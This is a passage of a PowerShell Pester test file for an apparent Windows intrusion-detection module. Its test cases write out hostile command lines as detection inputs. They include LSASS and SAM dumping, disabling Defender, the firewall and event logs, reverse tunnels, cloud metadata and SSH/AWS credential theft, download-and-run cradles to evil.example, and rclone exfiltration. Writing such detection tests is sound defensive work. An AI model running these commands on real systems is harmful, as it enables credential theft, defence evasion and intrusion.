            (@(Get-MDAction).Alvo | Sort-Object) -join ',' | Should -Be '192.168.0.90,203.0.113.7'
            (Get-MDRegistro -Regra 21).Total | Should -Be 1
        }
    }
}

Describe 'Força bruta sem IP (regra 20)' {
    BeforeAll {
        function EventoSemIp([string]$U = 'Administrador', [string]$Tipo = '3', [string]$Prog = '-', [string]$Ip = '-', [string]$Sub = '0xc000006a') {
            "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><EventID>4625</EventID><TimeCreated SystemTime='$((Get-Date).ToUniversalTime().ToString('o'))'/></System><EventData><Data Name='TargetUserName'>$U</Data><Data Name='Status'>0xc000006d</Data><Data Name='SubStatus'>$Sub</Data><Data Name='LogonType'>$Tipo</Data><Data Name='WorkstationName'>KALI</Data><Data Name='ProcessName'>$Prog</Data><Data Name='IpAddress'>$Ip</Data></EventData></Event>"
        }
    }
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); New-Item -ItemType Directory $env:MAISDETECT_HOME | Out-Null
        InModuleScope MaisDetect.Protect {
            $script:Pol = Get-MDDefaultPolicy; $script:Est = New-MDRuleState; $script:Est.HistoricoPronto = $true; $script:Sem = $script:Est.SemIp
            function script:Sf($Q, $G = 'fora', $P = '') { $script:Sem.Falhas.Add([pscustomobject]@{ Quando = $Q; Conta = 'administrador'; Tipo = '3'; Grupo = $G; Programa = $P; Estacao = 'KALI' }) }
        }
    }
    It 'lê o evento sem IP e separa a origem' {
        $evs = @((EventoSemIp), (EventoSemIp -Ip '203.0.113.5'), (EventoSemIp -Tipo 5 -Prog 'C:\Windows\System32\services.exe'), (EventoSemIp -Prog 'C:\App\ftp.exe'), (EventoSemIp -Sub '0xc0000071'), (EventoSemIp -Tipo 10 -Prog 'C:\Windows\System32\winlogon.exe'))
        InModuleScope MaisDetect.Protect -Parameters @{ evs = $evs } {
            $r = ConvertFrom-MDNoIpFailure $evs[0]; $r.Conta | Should -Be 'administrador'; $r.Grupo | Should -Be 'fora'; [math]::Abs(((Get-Date) - $r.Quando).TotalSeconds) | Should -BeLessThan 5
            ConvertFrom-MDNoIpFailure $evs[1] | Should -BeNullOrEmpty
            (ConvertFrom-MDNoIpFailure $evs[2]).Grupo | Should -Be 'servico'
            (ConvertFrom-MDNoIpFailure $evs[3]).Grupo | Should -Be 'programa'
            ConvertFrom-MDNoIpFailure $evs[4] | Should -BeNullOrEmpty
            (ConvertFrom-MDNoIpFailure $evs[5]).Grupo | Should -Be 'fora'
        }
    }
    It 'acha o atacante e deixa em paz quem só está conectado' {
        InModuleScope MaisDetect.Protect {
            $t = Get-Date
            # 50 erros em 10 min (300 por hora), cada um 1 s depois de uma conexão do atacante
            for ($i = 0; $i -lt 49; $i++) { $q = $t.AddSeconds(-590 + $i * 12); Add-MDRemoteConnection $script:Sem '203.0.113.5' $q.AddSeconds(-1); Sf $q }
            Add-MDRemoteConnection $script:Sem '198.51.100.7' $t.AddSeconds(-500)
            foreach ($i in 1..10) { Add-MDRemoteConnection $script:Sem '198.51.100.8' $t.AddSeconds(-600 + $i * 57) }   # monitor batendo a cada minuto
            $r = @(Step-MDNoIpDecision -SemIp $script:Sem -Estado $script:Est -Policy $script:Pol)
            $r.Count | Should -Be 1; $r[0].Ip | Should -Be '203.0.113.5'; $r[0].Regra | Should -Be 20
        }
    }
    It 'não bloqueia quem já entrou com senha certa: avisa e espera decisão' {
        InModuleScope MaisDetect.Protect {
            Add-MDKnownLogon -Estado $script:Est -Ip '203.0.113.5' -Usuario 'joao'
            $t = Get-Date
            for ($i = 0; $i -lt 20; $i++) { $q = $t.AddSeconds(-500 + $i * 20); Add-MDRemoteConnection $script:Sem '203.0.113.5' $q.AddSeconds(-1); Sf $q }
            @(Step-MDNoIpDecision -SemIp $script:Sem -Estado $script:Est -Policy $script:Pol).Count | Should -Be 0
            $i = (Get-MDRegistro -Regra 20).Itens[0]; $i.Acao | Should -Be 'Aguarda decisão'; $i.Origem | Should -Be '203.0.113.5'; $i.Mensagem | Should -Match 'KALI'
        }
    }
    It 'conexões ao acaso não viram bloqueio (200 sorteios)' {
        InModuleScope MaisDetect.Protect {
            $rnd = New-Object Random 7; $t = Get-Date; $erros = 0
            for ($k = 0; $k -lt 200; $k++) {
                $f = @(1..60 | ForEach-Object { $t.AddSeconds(-600 * $rnd.NextDouble()) }); $c = @{ 'x' = (New-Object System.Collections.Generic.List[datetime]) }
                foreach ($j in 1..15) { $c['x'].Add($t.AddSeconds(-600 * $rnd.NextDouble())) }
                if (@(Get-MDNoIpSuspect -Falhas $f -Conexoes $c)[0].Certeza) { $erros++ }
            }
            $erros | Should -Be 0
        }
    }
    It 'serviço da própria máquina com senha antiga: só avisa, com o nome' {
        InModuleScope MaisDetect.Protect {
            foreach ($i in 1..12) { Sf (Get-Date) 'servico' 'C:\Windows\System32\services.exe' }
            @(Step-MDNoIpDecision -SemIp $script:Sem -Estado $script:Est -Policy $script:Pol).Count | Should -Be 0
            $i = (Get-MDRegistro -Regra 20).Itens[0]; $i.Acao | Should -Be 'Avisou'; $i.Mensagem | Should -Match 'um serviço do Windows'
        }
    }
    It 'lê a senha recusada nos logs de FTP' {
        InModuleScope MaisDetect.Protect {
            (ConvertFrom-MDFtpLine -Tipo FileZilla -Linha '2023-05-01T09:51:55.216Z << [FTP Session 12 203.0.113.9] 530 Login incorrect.').Ip | Should -Be '203.0.113.9'
            ConvertFrom-MDFtpLine -Tipo FileZilla -Linha '2023-05-01T09:51:55.216Z << [FTP Session 12 203.0.113.9 uk] 230 Login successful.' | Should -BeNullOrEmpty
            ConvertFrom-MDFtpLine -Tipo FileZilla -Linha '2023-05-01T09:51:55.216Z << [FTP Session 12 203.0.113.9] 530 Please log in with USER and PASS first.' | Should -BeNullOrEmpty
            (ConvertFrom-MDFtpLine -Tipo FileZilla -Linha '(000012)23/12/2026 10:00:00 - (not logged in) (203.0.113.9)> 530 Login or password incorrect!').Ip | Should -Be '203.0.113.9'
            $c = 'date time c-ip cs-username s-ip s-port cs-method cs-uri-stem sc-status'.Split(' ')
            (ConvertFrom-MDFtpLine -Tipo IIS -Campos $c -Linha '2026-12-24 10:00:00 203.0.113.9 adm 10.0.0.1 21 PASS *** 530').Usuario | Should -Be 'adm'
            ConvertFrom-MDFtpLine -Tipo IIS -Campos $c -Linha '2026-12-24 10:00:00 203.0.113.9 adm 10.0.0.1 21 PASS *** 230' | Should -BeNullOrEmpty
        }
    }
    It 'acompanha o log do FTP só do ponto em que começou, com a conta tentada' {
        InModuleScope MaisDetect.Protect {
            $script:ArqFtp = Join-Path $env:MAISDETECT_HOME 'ftp.log'
            [IO.File]::WriteAllText($script:ArqFtp, "2023-05-01T09:00:00Z << [FTP Session 1 203.0.113.1] 530 Login incorrect.`r`n")
            Mock Get-MDFtpLogFile { [pscustomobject]@{ Arquivo = $script:ArqFtp; Tipo = 'FileZilla' } }
            @(Step-MDFtpLog -SemIp $script:Sem).Count | Should -Be 0
            [IO.File]::AppendAllText($script:ArqFtp, "2023-05-01T09:00:01Z >> [FTP Session 2 203.0.113.2] USER admin`r`n2023-05-01T09:00:02Z << [FTP Session 2 203.0.113.2] 530 Login inc")
            $script:Sem.ProxFtp = [datetime]::MinValue; @(Step-MDFtpLog -SemIp $script:Sem).Count | Should -Be 0
            [IO.File]::AppendAllText($script:ArqFtp, "orrect.`r`n"); $script:Sem.ProxFtp = [datetime]::MinValue
            $r = @(Step-MDFtpLog -SemIp $script:Sem); $r.Count | Should -Be 1; $r[0].Ip | Should -Be '203.0.113.2'; $r[0].Usuario | Should -Be 'admin'
        }
    }
}

Describe 'Regras de programa (6 a 19)' {
    BeforeEach { $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); New-Item -ItemType Directory $env:MAISDETECT_HOME | Out-Null }

    It 'regra <R>: <L>' -ForEach @(
        @{ R = 6; N = 'PSEXESVC.exe'; P = 'services.exe'; L = 'C:\Windows\PSEXESVC.exe' }
        @{ R = 7; N = 'cmd.exe'; P = 'C:\Windows\System32\wbem\WmiPrvSE.exe'; L = 'cmd /c whoami' }
        @{ R = 8; N = 'wsmprovhost.exe'; P = 'svchost.exe'; L = 'wsmprovhost.exe -Embedding' }
        @{ R = 11; N = 'netsh.exe'; P = 'cmd.exe'; L = 'netsh interface portproxy add v4tov4 listenport=8080 connectaddress=10.0.0.5 connectport=3389' }
        @{ R = 12; N = 'plink.exe'; P = 'cmd.exe'; L = 'plink.exe -ssh -N -R 3389:127.0.0.1:3389 root@203.0.113.5' }
        @{ R = 12; N = 'svc.exe'; P = 'cmd.exe'; L = 'svc.exe client 203.0.113.5:443 R:socks' }
        @{ R = 12; N = 'ngrok.exe'; P = 'cmd.exe'; L = 'ngrok.exe tcp 3389' }
        @{ R = 14; N = 'rundll32.exe'; P = 'cmd.exe'; L = 'rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\t\x.dmp full' }
        @{ R = 14; N = 'procdump64.exe'; P = 'cmd.exe'; L = 'procdump64 -accepteula -ma lsass.exe x.dmp' }
        @{ R = 14; N = 'procdump64.exe'; P = 'cmd.exe'; L = 'procdump64 -accepteula -ma 712 x.dmp' }
        @{ R = 15; N = 'reg.exe'; P = 'cmd.exe'; L = 'reg save HKLM\SAM c:\t\sam' }
        @{ R = 15; N = 'ntdsutil.exe'; P = 'cmd.exe'; L = 'ntdsutil "ac i ntds" "ifm" "create full c:\t" q q' }
        @{ R = 16; N = 'a.exe'; P = 'cmd.exe'; L = 'a.exe "privilege::debug" exit' }
        @{ R = 17; N = 'powershell.exe'; P = 'cmd.exe'; L = 'powershell Set-MpPreference -DisableRealtimeMonitoring $true' }
        @{ R = 17; N = 'net.exe'; P = 'cmd.exe'; L = 'net stop WinDefend' }
        @{ R = 18; N = 'netsh.exe'; P = 'cmd.exe'; L = 'netsh advfirewall set allprofiles state off' }
        @{ R = 18; N = 'cmd.exe'; P = 'explorer.exe'; L = 'cmd /c n^etsh adv^firewall set allprofiles state "off"' }
        @{ R = 19; N = 'auditpol.exe'; P = 'cmd.exe'; L = 'auditpol /clear /y' }
        @{ R = 51; N = 'wevtutil.exe'; P = 'cmd.exe'; L = 'wevtutil sl Security /e:false' }
        @{ R = 51; N = 'net.exe'; P = 'cmd.exe'; L = 'net stop eventlog' }
        @{ R = 51; N = 'sc.exe'; P = 'cmd.exe'; L = 'sc config eventlog start= disabled' }
    ) {
        InModuleScope MaisDetect.Protect -Parameters @{ N = $N; P = $P; L = $L; R = $R } {
            (Test-MDProcessRule -LsassPid 712 -Processo ([pscustomobject]@{ Nome = $N; Pai = $P; Linha = $L; Caminho = ''; Usuario = '' })).Regra | Should -Be $R
        }
    }
    It 'pega o comando escondido em base64' {
        $b = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Set-NetFirewallProfile -All -Enabled False'))
        InModuleScope MaisDetect.Protect -Parameters @{ b = $b } { (Test-MDProcessRule -Processo ([pscustomobject]@{ Nome = 'powershell.exe'; Pai = ''; Linha = "powershell -enc $b"; Caminho = '' })).Regra | Should -Be 18 }
    }
    It 'uso normal não dispara: <L>' -ForEach @(
        @{ N = 'netsh.exe'; L = 'netsh advfirewall show allprofiles' }, @{ N = 'netsh.exe'; L = 'netsh advfirewall set allprofiles state on' }, @{ N = 'netsh.exe'; L = 'netsh interface portproxy show all' }
        @{ N = 'plink.exe'; L = 'plink.exe -batch -P 22 user@host ls' }, @{ N = 'ssh.exe'; L = 'ssh -i key user@host' }, @{ N = 'reg.exe'; L = 'reg query HKLM\SAM' }, @{ N = 'reg.exe'; L = 'reg export HKLM\SOFTWARE\Empresa x.reg' }
        @{ N = 'auditpol.exe'; L = 'auditpol /get /category:*' }, @{ N = 'wevtutil.exe'; L = 'wevtutil qe Security /c:5' }, @{ N = 'net.exe'; L = 'net stop spooler' }, @{ N = 'sc.exe'; L = 'sc query WinDefend' }
        @{ N = 'powershell.exe'; L = 'powershell Get-MpPreference' }, @{ N = 'powershell.exe'; L = 'powershell Set-MpPreference -ExclusionPath C:\Dados' }, @{ N = 'chrome.exe'; L = 'chrome.exe https://site/?q=privilege::debug' }
        @{ N = 'notepad.exe'; L = 'notepad C:\lsass-dump.txt' }, @{ N = 'procdump.exe'; L = 'procdump -ma 4711 app.dmp' }, @{ N = 'robocopy.exe'; L = 'robocopy D:\Dados E:\Backup /mir' }, @{ N = 'java.exe'; L = 'java -jar client.jar server R1' }
        @{ N = 'cmd.exe'; L = 'cmd /c dir' }, @{ N = 'taskkill.exe'; L = 'taskkill /im excel.exe /f' }, @{ N = 'conhost.exe'; L = 'conhost.exe 0xffffffff'; P = 'wsmprovhost.exe' }
    ) {
        InModuleScope MaisDetect.Protect -Parameters @{ N = $N; L = $L; P = "$P" } { Test-MDProcessRule -LsassPid 712 -Processo ([pscustomobject]@{ Nome = $N; Pai = $P; Linha = $L; Caminho = ''; Usuario = '' }) | Should -BeNullOrEmpty }
    }
    It 'serviço suspeito (<S>): <C>' -ForEach @(
        @{ C = '%COMSPEC% /C echo x > \\127.0.0.1\C$\x'; S = $true }, @{ C = 'powershell -nop -w hidden'; S = $true }, @{ C = 'C:\Windows\aBcDeFgH.exe'; S = $true }, @{ C = 'C:\Users\Public\a.exe'; S = $true }, @{ C = '\\10.0.0.5\s\a.exe'; S = $true }
        @{ C = '"C:\Program Files\Empresa\app.exe" -svc'; S = $false }, @{ C = 'C:\Windows\System32\svchost.exe -k netsvcs'; S = $false }, @{ C = 'C:\ProgramData\Microsoft\Windows Defender\Definition Updates\x\MpKslDrv.sys'; S = $false }
        @{ C = '\??\C:\Windows\system32\drivers\x.sys'; S = $false }, @{ C = 'C:\Program Files\cmder\cmderx.exe'; S = $false }
    ) { InModuleScope MaisDetect.Protect -Parameters @{ C = $C; S = $S } { [bool](Test-MDSuspectService -Nome 'x' -Caminho $C) | Should -Be $S } }
    It 'varredura: 20 máquinas na mesma porta em 1 minuto, não 19 nem endereços de fora' {
        InModuleScope MaisDetect.Protect {
            $e = @{ Portas = @{} }; $t = Get-Date
            Test-MDInternalScan -Estado $e -Agora $t -Conexoes @(1..19 | ForEach-Object { [pscustomobject]@{ Ip = "10.0.0.$_"; Porta = 445 } }) | Should -BeNullOrEmpty
            Test-MDInternalScan -Estado $e -Agora $t -Conexoes @(1..50 | ForEach-Object { [pscustomobject]@{ Ip = "203.0.113.$_"; Porta = 443 } }) | Should -BeNullOrEmpty
            (Test-MDInternalScan -Estado $e -Agora $t.AddSeconds(15) -Conexoes @([pscustomobject]@{ Ip = '10.0.0.20'; Porta = 445 })).Quantas | Should -Be 20
            Test-MDInternalScan -Estado $e -Agora $t.AddSeconds(90) -Conexoes @() | Should -BeNullOrEmpty
        }
    }
    It 'pausa o programa só com a regra ativada' {
        InModuleScope MaisDetect.Protect {
            Mock Suspend-MDProcess { [pscustomobject]@{ Id = 'abc' } }
            $pol = Get-MDDefaultPolicy; $e = New-MDRuleState
            Invoke-MDRuleHit -Regra 14 -Policy $pol -Estado $e -Texto 'x' -ProcessId 999 | Should -Be 'Pausou o programa'
            Invoke-MDRuleHit -Regra 12 -Policy $pol -Estado $e -Texto 'x' -ProcessId 999 | Should -Be 'Só observou'
            $pol.Regras.Estagios = [pscustomobject]@{ '14' = 'Desligado' }
            Invoke-MDRuleHit -Regra 14 -Policy $pol -Estado $e -Texto 'x' -ProcessId 999 | Should -Be ''
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly
        }
    }
    It 'o teste do painel é reconhecido só com a linha exata' {
        InModuleScope MaisDetect.Protect {
            $arg = '/d /c rem MaisDetect-teste-abc netsh advfirewall set allprofiles state off'
            [IO.File]::WriteAllText((Get-MDRuleTestPath), (ConvertTo-Json -Compress -Depth 4 @{ Itens = @(@{ Id = 'abc'; Regra = 18; Argumentos = $arg }) }))
            (Test-MDRuleTestLine "`"C:\Windows\System32\cmd.exe`" $arg").Regra | Should -Be 18
            Test-MDRuleTestLine "`"C:\Windows\System32\cmd.exe`" /c netsh advfirewall set allprofiles state off & rem $arg" | Should -BeNullOrEmpty
            (Get-Item (Get-MDRuleTestPath)).LastWriteTime = (Get-Date).AddMinutes(-6)
            Test-MDRuleTestLine "`"C:\Windows\System32\cmd.exe`" $arg" | Should -BeNullOrEmpty
            $s = Test-MDInternalSimulation -Policy (Get-MDDefaultPolicy); $s[1] | Should -BeTrue; $s[2] | Should -BeTrue; $s[3] | Should -BeTrue
        }
    }
    It 'regra em Observar: ransomware, minerador e IP de fora só avisam' {
        InModuleScope MaisDetect.Protect {
            Mock Suspend-MDProcess { }; Mock New-NetFirewallRule { }
            $pol = Get-MDDefaultPolicy; $pol.Regras.Estagios = [pscustomobject]@{ '21' = 'Observar'; '24' = 'Observar'; '27' = 'Observar' }
            Invoke-MDRansomwareResponse -Motivo 'x' -ProcessId 999 -Policy $pol -Evidencia Cifra -Confirm:$false
            [void](Invoke-MDMiningResponse -Deteccao ([pscustomobject]@{ Pid = 999; Nome = 'm.exe'; Caminho = ''; Motivo = 'x'; Forte = $true; Ips = @(); Cpu = 0 }) -Policy $pol -Confirm:$false)
            Invoke-MDSentinelBlock -Decisao ([pscustomobject]@{ Ip = '203.0.113.5'; Fonte = 'x'; Motivo = 'y' }) -Policy $pol -Estado (New-MDBruteForceState) -Contadores @{ IpsBloqueados = 0 }
            Should -Invoke Suspend-MDProcess -Times 0; Should -Invoke New-NetFirewallRule -Times 0
            @(Get-MDAction).Count | Should -Be 0
            @((Get-MDRegistro).Itens | Where-Object Acao -eq 'Só observou').Count | Should -Be 3
        }
    }
}

Describe 'Regras para cloud e Central (32 a 42)' {
    BeforeEach { $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); New-Item -ItemType Directory $env:MAISDETECT_HOME | Out-Null; InModuleScope MaisDetect.Protect { $script:MDCentralFila.Clear() } }
    It 'pega como regra <R> (pausa: <P>): <L>' -ForEach @(
        @{ R = 32; P = $false; N = 'curl.exe'; L = 'curl -H "Authorization: Bearer Oracle" http://169.254.169.254/opc/v2/identity/cert.pem' }
        @{ R = 32; P = $true; N = 'powershell.exe'; L = 'powershell -w hidden irm http://169.254.169.254/latest/meta-data/iam/security-credentials/role' }
        @{ R = 32; P = $true; N = 'x.exe'; C = 'C:\Users\Public\x.exe'; L = 'x.exe http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018' }
        @{ R = 33; P = $false; N = 'cmd.exe'; L = 'cmd /c type C:\Users\joao\.aws\credentials' }, @{ R = 33; P = $false; N = 'robocopy.exe'; L = 'robocopy C:\Users\joao\.ssh\id_rsa D:\x' }
        @{ R = 33; P = $false; N = 'powershell.exe'; L = 'powershell Get-Content $env:USERPROFILE/.oci/config' }
        @{ R = 34; P = $false; N = 'net.exe'; L = 'net stop VeeamBackupSvc' }, @{ R = 34; P = $false; N = 'sc.exe'; L = 'sc stop OCA' }, @{ R = 34; P = $false; N = 'powershell.exe'; L = 'powershell Stop-Service -Name AmazonSSMAgent -Force' }
        @{ R = 36; P = $true; N = 'cmd.exe'; A = 'C:\Windows\System32\inetsrv\w3wp.exe'; L = 'cmd.exe /c whoami' }, @{ R = 36; P = $true; N = 'whoami.exe'; A = 'C:\x\sqlservr.exe'; L = 'whoami /priv' }
        @{ R = 36; P = $false; N = 'cmd.exe'; A = 'C:\php\php-cgi.exe'; L = 'cmd.exe /c "C:\Tools\wkhtmltopdf.exe a.html b.pdf"' }
        @{ R = 37; P = $true; N = 'powershell.exe'; L = 'powershell -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString(''http://evil.example/a.ps1'')"' }
        @{ R = 37; P = $true; N = 'powershell.exe'; L = 'powershell -c "iwr http://203.0.113.9/a.exe -OutFile a.exe; Start-Process a.exe"' }
        @{ R = 37; P = $true; N = 'mshta.exe'; L = 'mshta http://evil.example/a.hta' }, @{ R = 37; P = $false; N = 'certutil.exe'; L = 'certutil -urlcache -split -f http://evil.example/a.exe' }
        @{ R = 39; P = $true; N = 'rclone.exe'; L = 'rclone copy D:\Dados mega:x' }, @{ R = 39; P = $true; N = 'svc.exe'; L = 'svc.exe copy D:\Dados nuvem:x --transfers 20 --config c' }
    ) {
        InModuleScope MaisDetect.Protect -Parameters @{ R = $R; P = $P; N = $N; L = $L; C = "$C"; A = "$A" } {
            $d = Test-MDProcessRule -LsassPid 712 -Processo ([pscustomobject]@{ Nome = $N; Pai = $A; Linha = $L; Caminho = $C; Usuario = '' })
            $d.Regra | Should -Be $R; [bool]$d.Pausar | Should -Be $P; $d.SoRegistro | Should -BeFalse
        }
    }
    It 'comando em base64 também conta' {
        InModuleScope MaisDetect.Protect {
            $b = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("iex (iwr 'http://evil.example/a').Content"))
            (Test-MDProcessRule -Processo ([pscustomobject]@{ Nome = 'powershell.exe'; Pai = ''; Linha = "powershell -enc $b"; Caminho = ''; Usuario = '' })).Pausar | Should -BeTrue
        }
    }
    It 'uso normal não dispara: <L>' -ForEach @(
        @{ N = 'powershell.exe'; A = 'C:\WindowsAzure\Packages\WaAppAgent.exe'; L = 'powershell irm http://169.254.169.254/metadata/identity/oauth2/token' }
        @{ N = 'x.exe'; C = 'C:\Program Files\Amazon\SSM\amazon-ssm-agent.exe'; L = 'amazon-ssm-agent.exe http://169.254.169.254/latest/meta-data/iam/security-credentials/' }
        @{ N = 'ssh.exe'; L = 'ssh -i C:\Users\joao\.ssh\id_rsa opc@10.0.0.4' }, @{ N = 'cmd.exe'; L = 'cmd /c ssh -i C:\Users\joao\.ssh\id_rsa opc@10.0.0.4' }, @{ N = 'cmd.exe'; L = 'cmd /c type C:\Users\joao\.ssh\id_rsa.pub' }
        @{ N = 'aws.exe'; L = 'aws s3 cp a s3://b' }, @{ N = 'net.exe'; L = 'net start VeeamBackupSvc' }, @{ N = 'sc.exe'; L = 'sc config OCA start= auto' }, @{ N = 'net.exe'; L = 'net stop spooler' }
        @{ N = 'csc.exe'; A = 'C:\Windows\System32\inetsrv\w3wp.exe'; L = 'csc.exe /noconfig @x' }, @{ N = 'cmd.exe'; A = 'C:\Windows\explorer.exe'; L = 'cmd.exe /c whoami' }
        @{ N = 'powershell.exe'; L = 'powershell -w hidden -File C:\Scripts\backup.ps1' }, @{ N = 'powershell.exe'; L = 'powershell Invoke-WebRequest https://site.com/a.zip -OutFile a.zip' }
        @{ N = 'robocopy.exe'; L = 'robocopy D:\Dados E:\Backup /mir' }, @{ N = 'git.exe'; L = 'git clone https://github.com/a/b' }
    ) {
        InModuleScope MaisDetect.Protect -Parameters @{ N = $N; L = $L; C = "$C"; A = "$A" } { Test-MDProcessRule -LsassPid 712 -Processo ([pscustomobject]@{ Nome = $N; Pai = $A; Linha = $L; Caminho = $C; Usuario = '' }) | Should -BeNullOrEmpty }
    }
    It 'instalador conhecido (Chocolatey) e leitura comum dos metadados só vão para o registro' {
        InModuleScope MaisDetect.Protect {
            (Test-MDProcessRule -Processo ([pscustomobject]@{ Nome = 'powershell.exe'; Pai = ''; Linha = "powershell -w hidden iex ((New-Object Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))"; Caminho = ''; Usuario = '' })).SoRegistro | Should -BeTrue
            (Test-MDProcessRule -Processo ([pscustomobject]@{ Nome = 'curl.exe'; Pai = ''; Linha = 'curl http://169.254.169.254/opc/v2/instance/region'; Caminho = ''; Usuario = '' })).SoRegistro | Should -BeTrue
        }
    }
    It 'só pausa com certeza e com a regra ativada' {
        InModuleScope MaisDetect.Protect {
            Mock Suspend-MDProcess { [pscustomobject]@{ Id = 'abc' } }
            $pol = Get-MDDefaultPolicy; $e = New-MDRuleState
            $p = [pscustomobject]@{ Nome = 'cmd.exe'; Pai = 'w3wp.exe'; PaiPid = 10; Linha = 'cmd /c whoami'; Caminho = 'C:\Windows\System32\cmd.exe'; Usuario = 'IIS\site'; UsuarioAlvo = ''; Pid = 4321; LogonId = '' }
            Invoke-MDProcessRule -Processo $p -Policy $pol -Estado $e | Should -Be 'Pausou o programa'
            $p.Linha = 'cmd /c C:\Tools\gera.exe 1'
            Invoke-MDProcessRule -Processo $p -Policy $pol -Estado $e | Should -Be 'Avisou'
            $p.Linha = 'cmd /c C:\Tools\gera.exe 2'
            Invoke-MDProcessRule -Processo $p -Policy $pol -Estado $e | Should -Be ''
            $r = [pscustomobject]@{ Nome = 'rclone.exe'; Pai = ''; PaiPid = 0; Linha = 'rclone copy a b:'; Caminho = ''; Usuario = 'x'; UsuarioAlvo = ''; Pid = 4322; LogonId = '' }
            Invoke-MDProcessRule -Processo $r -Policy $pol -Estado $e | Should -Be 'Só observou'
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly
        }
    }
    It 'regra 38: ataque que acerta a senha, não quem errou a própria senha' {
        InModuleScope MaisDetect.Protect {
            $pol = Get-MDDefaultPolicy; $t = Get-Date
            $novo = { $e = New-MDRuleState; $e.HistoricoPronto = $true; $e }
            $e = & $novo; 1..5 | ForEach-Object { Add-MDLogonError -Estado $e -Ip '203.0.113.9' -Usuario "u$($_ % 3)" -Quando $t.AddSeconds(-60 + 10 * $_) -Fonte 'a' }
            (Test-MDLogonAfterErrors -Estado $e -Ip '203.0.113.9' -Usuario 'maria' -Policy $pol).Bloquear | Should -BeTrue
            $e = & $novo; 1..5 | ForEach-Object { Add-MDLogonError -Estado $e -Ip '203.0.113.9' -Usuario 'maria' -Quando $t.AddSeconds(-20 + 2 * $_) -Fonte 'a' }
            (Test-MDLogonAfterErrors -Estado $e -Ip '203.0.113.9' -Usuario 'EMPRESA\Maria' -Policy $pol).Bloquear | Should -BeTrue
            # Pessoa: 6 erros devagar, ou máquina que já entrava com a conta
            $e = & $novo; 1..6 | ForEach-Object { Add-MDLogonError -Estado $e -Ip '203.0.113.9' -Usuario 'maria' -Quando $t.AddSeconds(-300 + 20 * $_) -Fonte 'a' }
            Test-MDLogonAfterErrors -Estado $e -Ip '203.0.113.9' -Usuario 'maria' -Policy $pol | Should -BeNullOrEmpty
            $e = & $novo; Add-MDKnownLogon -Estado $e -Ip '10.0.0.7' -Usuario 'maria'; 1..15 | ForEach-Object { Add-MDLogonError -Estado $e -Ip '10.0.0.7' -Usuario 'maria' -Quando $t.AddSeconds(-1 * $_) -Fonte 'a' }
            Test-MDLogonAfterErrors -Estado $e -Ip '10.0.0.7' -Usuario 'maria' -Policy $pol | Should -BeNullOrEmpty
            # O mesmo erro em dois registros do Windows não conta em dobro
            $e = & $novo; 1..5 | ForEach-Object { $q = $t.AddSeconds(-300 + 40 * $_); Add-MDLogonError -Estado $e -Ip '203.0.113.9' -Usuario 'maria' -Quando $q -Fonte 'a'; Add-MDLogonError -Estado $e -Ip '203.0.113.9' -Usuario 'maria' -Quando $q -Fonte 'b' }
            Test-MDLogonAfterErrors -Estado $e -Ip '203.0.113.9' -Usuario 'maria' -Policy $pol | Should -BeNullOrEmpty
            # Sem IP: avisa, não bloqueia
            $e = & $novo; 1..10 | ForEach-Object { Add-MDLogonError -Estado $e -Usuario 'maria' -Quando $t.AddSeconds(-1 * $_) -Fonte 'sem IP' }
            (Test-MDLogonAfterErrors -Estado $e -Ip '203.0.113.9' -Usuario 'maria' -Policy $pol).Bloquear | Should -BeFalse
        }
    }
    It 'regra 38 bloqueia o IP, avisa da conta e conta para a Central' {
        InModuleScope MaisDetect.Protect {
            Mock Sync-MDIpBlockRules { 1 }
            $pol = Get-MDDefaultPolicy; $e = New-MDRuleState; $e.HistoricoPronto = $true
            1..5 | ForEach-Object { Add-MDLogonError -Estado $e -Ip '203.0.113.9' -Usuario 'maria' -Quando (Get-Date).AddSeconds(-1 * $_) -Fonte 'a' }
            Invoke-MDLogonRule -Logon @('203.0.113.9', 'maria', '10') -Policy $pol -Estado $e | Should -Be 'Bloqueou'
            $r = @((Get-MDRegistro -Regra 38).Itens)[0]; $r.Mensagem | Should -Match 'comprometida'; $r.Acao | Should -Be 'Bloqueou'
            $script:MDCentralFila.Count | Should -Be 1; $script:MDCentralFila[0].Regra | Should -Be 38
            $e.Central.Logons.Count | Should -Be 1
            [void](Invoke-MDLogonRule -Logon @('203.0.113.9', 'maria', '10') -Policy $pol -Estado $e); $e.Central.Logons.Count | Should -Be 1
        }
    }
    It 'regra 38 avisa da conta mesmo se a máquina interna já foi bloqueada pelas senhas erradas' {
        InModuleScope MaisDetect.Protect {
            Mock Sync-MDIpBlockRules { 1 }
            $pol = Get-MDDefaultPolicy; $e = New-MDRuleState; $e.HistoricoPronto = $true
            [void](Block-MDInternalMachine -Ip '10.0.0.7' -Regra 3 -Motivo 'errou a senha 10 vezes' -Policy $pol)
            1..12 | ForEach-Object { Add-MDLogonError -Estado $e -Ip '10.0.0.7' -Usuario 'maria' -Quando (Get-Date).AddSeconds(-1 * $_) -Fonte 'a' }
            Invoke-MDLogonRule -Logon @('10.0.0.7', 'maria', '3') -Policy $pol -Estado $e | Should -Be 'Avisou'
            $r = @((Get-MDRegistro -Regra 38).Itens)[0]; $r.Mensagem | Should -Match 'comprometida'; $r.Mensagem | Should -Match 'já tinha sido bloqueada'
        }
    }
    It 'porta exposta: um aviso por porta por dia, mesmo reiniciando a Sentinela, e a rede liberada não conta' {
        InModuleScope MaisDetect.Protect {
            Mock Get-Service { }
            $script:MDSentinelModo = 'nativo'
            $pol = Get-MDDefaultPolicy; $pol.Allowlist = @('198.51.100.0/24'); $e = New-MDRuleState
            [void](Invoke-MDNetworkFinding -Achado @('porta', '3389', '198.51.100.7') -Policy $pol -Estado $e); Invoke-MDCloudMinute -Policy $pol -Estado $e
            @((Get-MDRegistro -Regra 35).Itens).Count | Should -Be 0
